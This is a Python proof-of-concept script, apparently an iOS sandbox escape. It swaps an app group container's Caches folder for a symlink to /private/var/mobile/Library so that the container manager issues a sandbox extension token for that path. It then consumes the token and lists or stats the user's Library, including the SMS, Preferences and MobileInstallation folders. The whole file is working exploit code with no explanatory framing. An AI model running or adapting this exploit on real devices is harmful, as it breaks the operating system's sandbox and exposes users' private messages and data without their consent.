import ctypes, os, sys

G = "group.libterm"
TARGET = "/private/var/mobile/Library"

cm = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')
libc.sandbox_extension_consume.restype = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes = [ctypes.c_void_p]
xpc.xpc_array_create.restype = ctypes.c_void_p
xpc.xpc_array_create.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype = ctypes.c_void_p
xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_create.restype = ctypes.c_void_p
cm.container_query_get_single_result.restype = ctypes.c_void_p
cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
cm.container_object_get_path.restype = ctypes.c_char_p
cm.container_object_get_path.argtypes = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
cm.container_query_free.argtypes = [ctypes.c_void_p]
cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]

def q(grp, part, flags):
    qq = cm.container_query_create()
    if not qq: return None, None
    cm.container_query_set_class(qq, 7)
    arr = xpc.xpc_array_create(None, 0)
    xpc.xpc_array_append_value(arr, xpc.xpc_string_create(grp.encode()))
    cm.container_query_set_group_identifiers(qq, arr)
    cm.container_query_operation_set_part(qq, part)
    cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq); return None, None
    p = cm.container_object_get_path(obj)
    tp = cm.container_copy_sandbox_token(obj)
    tok = ctypes.string_at(tp).decode() if tp else None
    if tp: libc.free(tp)
    cm.container_query_free(qq)
    return (p.decode() if p else None), tok

def tokpath(tok):
    if not tok: return None
    for piece in tok.split(";"):
        if piece.startswith("/"): return piece
    return None

print("BEFORE: can we list Library?", flush=True)
try:
    print("  listdir:", os.listdir(TARGET)[:5], flush=True)
except Exception as e:
    print("  ERR:", e, flush=True)

print("\nSTEP0: container", flush=True)
cont, _ = q(G, 0, 0x900000001)
print("  container:", cont, flush=True)
if not cont: sys.exit(1)

lib = cont + "/Library"
caches = lib + "/Caches"
bak = caches + ".splork_lib_bak"

print("\nSTEP1: symlink Caches -> %s" % TARGET, flush=True)
os.makedirs(lib, exist_ok=True)
if os.path.islink(caches):
    os.unlink(caches); print("  removed stale symlink", flush=True)
if os.path.exists(bak):
    os.rename(bak, bak + "." + str(os.getpid())); print("  stale bak moved", flush=True)
if not os.path.exists(caches):
    os.makedirs(caches); print("  fresh Caches", flush=True)
os.rename(caches, bak); print("  backup ->", bak, flush=True)
os.symlink(TARGET, caches); print("  symlink ->", TARGET, flush=True)

print("\nSTEP2: query with symlink", flush=True)
p, tok = q(G, 3, 0x8100000000)
print("  token path:", p, flush=True)
print("  token len:", len(tok) if tok else 0, flush=True)

print("\nSTEP3: restore symlink", flush=True)
if os.path.islink(caches):
    os.unlink(caches); print("  symlink gone", flush=True)
os.rename(bak, caches); print("  restored", flush=True)

print("\nSTEP4: consume & test", flush=True)
if tok:
    tp = tokpath(tok)
    print("  tok_path:", tp, flush=True)
    if tp and tp.startswith(TARGET):
        h = libc.sandbox_extension_consume(tok.encode() + b"\0")
        print("  handle:", h, flush=True)
        if h >= 0:
            print("\nAFTER: Library access test", flush=True)
            try:
                ents = os.listdir(TARGET)
                print("  listdir OK (%d entries): %s" % (len(ents), ents[:10]), flush=True)
            except Exception as e:
                print("  listdir ERR:", e, flush=True)
            for sub in ["Caches", "Preferences", "Application Support", "SMS", "MobileInstallation"]:
                p2 = os.path.join(TARGET, sub)
                try:
                    st = os.stat(p2)
                    print("  stat %s -> size=%d ino=%d" % (sub, st.st_size, st.st_ino), flush=True)
                except Exception as e:
                    print("  stat %s -> %s" % (sub, e), flush=True)
            try:
                pref = os.path.join(TARGET, "Preferences")
                pref_list = os.listdir(pref)[:5]
                print("  Preferences sample:", pref_list, flush=True)
            except Exception as e:
                print("  Preferences ERR:", e, flush=True)
            libc.sandbox_extension_release(h)
            print("  released", flush=True)
    else:
        print("  tok_path not under Library", flush=True)
else:
    print("  no token", flush=True)

print("\n=== DONE ===", flush=True)
